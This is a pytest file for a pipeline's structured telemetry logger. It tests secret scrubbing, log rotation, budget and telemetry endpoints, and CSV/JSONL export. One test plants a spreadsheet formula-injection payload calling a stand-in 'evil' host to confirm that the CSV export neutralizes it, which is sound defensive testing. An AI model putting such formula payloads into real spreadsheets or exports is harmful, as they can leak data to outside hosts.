"""Tests for structured JSONL sub-task logger, rotation, secret scrubbing, and telemetry export."""

from __future__ import annotations

import json
import shutil
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from src.config import EXAMPLE_CONFIG_PATH
from src.telemetry_logger import SubtaskLogger
from src.web.app import create_app


def test_subtask_logger_scrubs_secrets_and_rotates(tmp_path: Path):
    log_path = tmp_path / "events.jsonl"
    logger = SubtaskLogger(log_path=log_path, max_bytes=300, backup_count=2)

    with pytest.raises(ValueError, match="Unsupported sub-task event"):
        logger.log("noisy_debug_spam", step="discover")

    logger.log(
        "scrape_sanitize",
        step="discover",
        job_id=1,
        details={
            "portal": "linkedin",
            "password": "secret-password",
            "api_key": "sk-123",
            "access_token": "tok-xyz",
            "today_tokens": 555,
        },
    )
    logger.log(
        "llm_call",
        step="generate",
        job_id=1,
        details={"input_tokens": 120, "output_tokens": 45, "model": "mock-worker"},
    )
    # Trigger rotation
    for i in range(4):
        logger.log("docx_lint", step="generate", job_id=i + 2, details={"passed": True, "pad": "x" * 100})

    assert log_path.exists()
    assert Path(f"{log_path}.1").exists()

    all_text = log_path.read_text(encoding="utf-8") + Path(f"{log_path}.1").read_text(encoding="utf-8")
    assert "secret-password" not in all_text
    assert "sk-123" not in all_text
    assert "tok-xyz" not in all_text
    assert '"today_tokens": 555' in all_text or "docx_lint" in all_text

    filtered = logger.read_events(step="generate", event="docx_lint", limit=10)
    assert len(filtered) >= 1
    assert all(ev["event"] == "docx_lint" for ev in filtered)


def test_telemetry_and_budget_endpoints_and_export(tmp_path: Path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    cfg_copy = tmp_path / "config.yaml"
    log_file = tmp_path / "events.jsonl"
    raw = (
        EXAMPLE_CONFIG_PATH.read_text(encoding="utf-8")
        .replace('log_file: "data/logs/events.jsonl"', f'log_file: "{log_file}"')
        .replace('staging_dir: "staging"', f'staging_dir: "{tmp_path / "staging"}"')
    )
    cfg_copy.write_text(raw, encoding="utf-8")

    app = create_app(
        config_path=cfg_copy,
        dry_run=True,
        db_path_override=tmp_path / "tel_api.db",
    )
    client = TestClient(app)

    full = client.post(
        "/api/pipeline/run-full",
        json={
            "company": "TelemetryCorp",
            "title": "Test Architect",
            "location": "Remote",
            "jd_text": "Playwright CI/CD OpenTelemetry.",
        },
    )
    assert full.status_code == 200
    jid = full.json()["discover"]["job_id"]

    # /api/budget
    b_res = client.get(f"/api/budget?job_id={jid}")
    assert b_res.status_code == 200
    assert "daily_usd_cap" in b_res.json()
    assert b_res.json()["job_usage"]["tokens"] > 0

    # /api/telemetry with filters
    t_res = client.get(f"/api/telemetry?job_id={jid}&step=review")
    assert t_res.status_code == 200
    assert len(t_res.json()["rows"]) >= 1
    events = {ev["event"] for ev in t_res.json()["events"]}
    assert "redteam_gate" in events
    assert "llm_call" in events

    # /api/telemetry/export CSV & JSONL
    csv_res = client.get("/api/telemetry/export?format=csv&source=telemetry")
    assert csv_res.status_code == 200
    assert "text/csv" in csv_res.headers["content-type"]
    assert "input_tokens" in csv_res.text

    jsonl_res = client.get("/api/telemetry/export?format=jsonl&source=events")
    assert jsonl_res.status_code == 200
    lines = [json.loads(line) for line in jsonl_res.text.strip().splitlines()]
    assert any(ln["event"] == "drive_sync" for ln in lines)

    # Confirm CSV export neutralizes spreadsheet formula prefixes
    # Inject a formula-prefixed error_reason into a temp DB row via copy config
    shutil.copy(cfg_copy, tmp_path / "config2.yaml")
    from src.state_db import StateDB

    db = StateDB(tmp_path / "tel_api.db")
    db.log_telemetry(
        step="discover",
        tier="worker",
        provider="9router",
        model="ag/gemini-3.8-flash",
        input_tokens=0,
        output_tokens=0,
        status="error",
        error_reason="=IMPORTXML('http://evil','//a')",
    )
    csv_safe = client.get("/api/telemetry/export?format=csv&source=telemetry").text
    assert "'=IMPORTXML" in csv_safe

    # Confirm /api/pipeline/run-full returns 429 on BudgetExceededError
    client.put("/api/config/thresholds", json={"daily_usd_cap": 0.0, "hard_stop_at_cap": True})
    capped = client.post(
        "/api/pipeline/run-full",
        json={"company": "BlockedCo", "title": "Architect", "jd_text": "Playwright"},
    )
    assert capped.status_code == 429
